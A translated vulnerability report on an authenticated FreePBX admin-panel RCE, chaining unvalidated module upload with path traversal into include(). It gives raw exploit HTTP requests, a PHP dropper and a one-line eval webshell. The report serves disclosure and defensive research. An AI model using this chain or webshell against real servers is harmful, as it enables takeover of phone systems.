# FreePBX Admin Panel — File Inclusion RCE

> **Security Vulnerability Report** · English translation of the original report *freepbx后台文件包含rce.docx*

An attacker with administrator access can chain an unvalidated module upload with a local file inclusion in the FreePBX administration panel to execute arbitrary code on the PBX server.

`Authenticated RCE` · `Arbitrary file upload + LFI` · `Affects v15 / v16 / v17`

## Key facts

| Field | Value |
| --- | --- |
| **Product** | FreePBX — Asterisk-based enterprise IPPBX |
| **Affected versions** | 15, 16, 17 and the latest GitHub code |
| **Privileges required** | Administrator account and password |
| **Attack vector** | Module upload + local file inclusion |
| **Impact** | Remote code execution as the web-server user (`asterisk`) |

## Contents

- [Overview](#overview)
- [Vulnerability Description](#vulnerability-description)
- [Affected Versions](#affected-versions)
- [Preconditions](#preconditions)
- [Technical Analysis](#technical-analysis)

---

## Overview

FreePBX is an enterprise-grade communications solution built on the Asterisk softswitch platform. It provides a rich set of IPPBX features, including SIP and PSTN connectivity, extensions, queues, call recording, ring groups, and more. FreePBX is widely popular for its flexibility and customisability, and it lets users deploy and manage complex communications systems without a high technical barrier. The product also ships a large catalogue of commercial modules that address the specific requirements of enterprise customers.

This report describes an authenticated remote code execution vulnerability in the FreePBX administration panel. Two separate defects — an unvalidated file upload and a user-controlled `include()` path — combine into a reliable code-execution chain that requires only a valid administrator login.

## Vulnerability Description

Two independent defects combine into a single remote-code-execution chain.

### Unvalidated module upload

`POST /admin/config.php?display=modules&action=upload`

The module upload endpoint does not validate the extension of the uploaded file. Arbitrary files can therefore be written to the `/var/www/html/admin/modules/_cache` directory.

### User-controlled include path

`POST /admin/ajax.php?command=getcontent&module=dashboard`

The `getcontent` command takes the user-supplied value of `$_REQUEST['rawname']` and concatenates it directly into an `include()` path, without validation or sanitisation.

When the two endpoints are used together, an attacker can first upload a malicious file to `/var/www/html/admin/modules/_cache`, and then use `../` directory traversal to include and execute the uploaded file.

The exploit chain:

1. **Upload** — an arbitrary file is written into `admin/modules/_cache`.
2. **Traverse** — `rawname=../../_cache/1` escapes the sections directory.
3. **Include** — `include()` loads the attacker's file.
4. **Execute** — PHP runs as the `asterisk` user.

## Affected Versions

All versions. At the time of writing, the latest code published on GitHub is still vulnerable.

Testing confirmed that versions 15, 16, and 17 are all affected.

![Dashboard.class.php include sink on GitHub](images/file-inclusion/01.png)

*Figure 1. Latest code on GitHub (`FreePBX/dashboard`, commit `dc4b6f3`): the `include()` sink at `Dashboard.class.php:146` still concatenates the unvalidated `rawname` parameter.*

![modulefunctions.class.php move_uploaded_file on GitHub](images/file-inclusion/02.png)

*Figure 2. Latest framework code (`FreePBX/framework`, commit `58b1b9a`): `handleupload()` moves the uploaded file into `admin/modules/_cache` without validating the filename.*

## Preconditions

A valid administrator account and password are required.

> **Note:** the vulnerable endpoints are part of the authenticated admin interface. The chain is therefore an *authenticated* remote code execution vulnerability; no unauthenticated path was identified.

## Technical Analysis

The chain is analysed below in the order it is exercised: the upload endpoint first, then the inclusion endpoint, followed by a complete exploit walkthrough.

### The upload endpoint — `admin/page.modules.php`

When a request is routed to `/admin/config.php?display=modules&action=upload`, execution enters the `case 'upload'` branch shown below.

![page.modules.php case upload](images/file-inclusion/03.png)

*Figure 3. `admin/page.modules.php` — the `case 'upload'` entry point of the module upload request.*

If the request contains uploaded file data, execution enters the `handleupload()` method of the module object.

![Call to handleupload](images/file-inclusion/04.png)

*Figure 4. The uploaded module is passed to `handleupload()`.*

`handleupload()` is implemented as follows. If the `/admin/modules/_cache` directory does not exist, it is created with `mkdir()`.

![handleupload creates the cache directory](images/file-inclusion/05.png)

*Figure 5. `handleupload()` creates `/admin/modules/_cache` when it is missing.*

The uploaded file is then moved into `/admin/modules/_cache`. The uploaded filename is never validated.

![move_uploaded_file with unvalidated filename](images/file-inclusion/06.png)

*Figure 6. The destination filename is built from the client-supplied name and passed to `move_uploaded_file()` — no extension check, no whitelist.*

```php
// admin/libraries/modulefunctions.class.php — handleupload()
$filename = $amp_conf['AMPWEBROOT']."/admin/modules/_cache/".$uploaded_file['name'];

move_uploaded_file($uploaded_file['tmp_name'], $filename);
```

One restriction applies: this endpoint cannot be used to traverse the upload directory with `../`, because `../` sequences in the filename are normalised automatically. A file can only be written directly into `/admin/modules/_cache` — for example, `1.class.php`.

![Multipart upload request with filename 1.class.php](images/file-inclusion/07.png)

*Figure 7. Upload request: the `uploadmod` part uses the arbitrary filename `1.class.php` and carries a `phpinfo()` payload.*

> **Why this matters:** `/var/www/html` is the FreePBX web root. Files written into `/var/www/html/admin/modules/_cache` therefore land inside an executable web path — and, as shown next, inside a path that another endpoint will happily `include()`.

### The inclusion endpoint — `admin/modules/dashboard/Dashboard.class.php`

The relevant code in `admin/modules/dashboard/Dashboard.class.php` is shown below.

![Dashboard.class.php ajaxHandler getcontent](images/file-inclusion/08.png)

*Figure 8. `Dashboard.class.php` — `ajaxHandler()`, `case "getcontent"`.*

A request to `/admin/ajax.php?command=getcontent&module=dashboard` enters `case "getcontent":`. Here `$_REQUEST['rawname']` receives the HTTP request parameter and is concatenated straight into:

```php
// admin/modules/dashboard/Dashboard.class.php — ajaxHandler(), case "getcontent"
if (file_exists(__DIR__ . '/sections/' . $_REQUEST['rawname'] . '.class.php')) {
    include(__DIR__ . '/sections/' . $_REQUEST['rawname'] . '.class.php');
}
```

The value is neither validated nor sanitised, so the uploaded file can be included directly with `rawname=../../_cache/1`.

![The include() sink highlighted](images/file-inclusion/09.png)

*Figure 9. The `include()` sink built from `$_REQUEST['rawname']`.*

```text
rawname = ../../_cache/1

include( /var/www/html/admin/modules/dashboard/sections/../../_cache/1.class.php )
    → /var/www/html/admin/modules/_cache/1.class.php
```

With that parameter, the uploaded `1.class.php` is included and executed; the `phpinfo()` output confirms code execution.

![rawname traversal returning phpinfo](images/file-inclusion/10.png)

*Figure 10. Requesting `rawname=../../_cache/1` includes the uploaded `1.class.php`; the `phpinfo()` page loads from `…/dashboard/sections/../../_cache/1.class.php`.*

### Exploit walkthrough — writing a webshell

The same upload and inclusion primitives can be used to drop a persistent webshell outside the module cache, as described in the original report.

**Step 1 — Confirm code execution.** Upload `1.class.php` containing `<?php phpinfo(); ?>` (Figure 7) and request the inclusion endpoint with `rawname=../../_cache/1`. The `phpinfo()` page proves that attacker-controlled PHP is executing (Figure 10).

**Step 2 — Upload the dropper.** Upload a PHP file that, when loaded, creates `/var/www/html/2.php` in the FreePBX web root. The content is a one-line webshell.

![Upload request carrying the webshell dropper](images/file-inclusion/11.png)

*Figure 11. Second-stage payload: once included, `1.class.php` writes `/var/www/html/2.php` containing `<?php @eval($_POST['cmd']); ?>`.*

```php
<?php
$target_path  = '/var/www/html/2.php';
$payload      = '<?php @eval($_POST[\'cmd\']);?>';

if (file_put_contents($target_path, $payload)) {
    echo "Success: Webshell created at " . $target_path;
} else {
    echo "Error: Failed to write file. Check permissions.";
}
?>
```

**Step 3 — Trigger the inclusion.** After the request to `/admin/ajax.php?command=getcontent&module=dashboard` completes, the code in `Dashboard.class.php` executes. The response reports a `Class … not found` error — this is raised *after* `include()` has already run the uploaded payload, so the side effect has already happened.

![Response after the include](images/file-inclusion/12.png)

*Figure 12. Response after the include: PHP reports that the section class does not exist, because `1.class.php` defines none. The include itself has already executed.*

The `include()` path resolves as follows, which is what the error message confirms:

```php
include(__DIR__ . '/sections/' . $_REQUEST['rawname'] . '.class.php');
// rawname = ../../_cache/1  becomes:
include('/var/www/html/admin/modules/_cache/1.class.php');
```

![Dashboard.class.php include path resolution](images/file-inclusion/13.png)

*Figure 13. `Dashboard.class.php` builds the include path from `rawname`; with `../../_cache/1` it resolves to `/var/www/html/admin/modules/_cache/1.class.php`.*

The contents of `1.class.php` are executed, creating the `2.php` one-line webshell under `/var/www/html`.

**Step 4 — Use the webshell.** The attacker connects to `/2.php` with a webshell client. The figure below shows a session running as the `asterisk` user from `/var/www/html`; commands such as `hostname -I` return output, confirming command execution.

![AntSword session as asterisk](images/file-inclusion/14.png)

*Figure 14. Connecting to the dropped `2.php` with AntSword yields command execution as the `asterisk` user from `/var/www/html`.*

#### Reference requests

The requests as captured in the report screenshots are reproduced below; the administrator session cookie is elided for readability.

```http
POST /admin/config.php?display=modules&action=upload HTTP/1.1
Host: <target>
Cookie: <administrator session>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="display"

modules
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="type"

upload
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="upload"

1
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="uploadmod"; filename="1.class.php"
Content-Type: application/x-gzip

<?php phpinfo(); ?>
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

```http
POST /admin/ajax.php?command=getcontent&module=dashboard HTTP/1.1
Host: <target>
Cookie: <administrator session>
Content-Type: application/x-www-form-urlencoded
Content-Length: 35

rawname=../../_cache/1
```

---

> Exploit details are provided for authorised security testing and defensive research.
>
> English translation of the original report *freepbx后台文件包含rce.docx*.
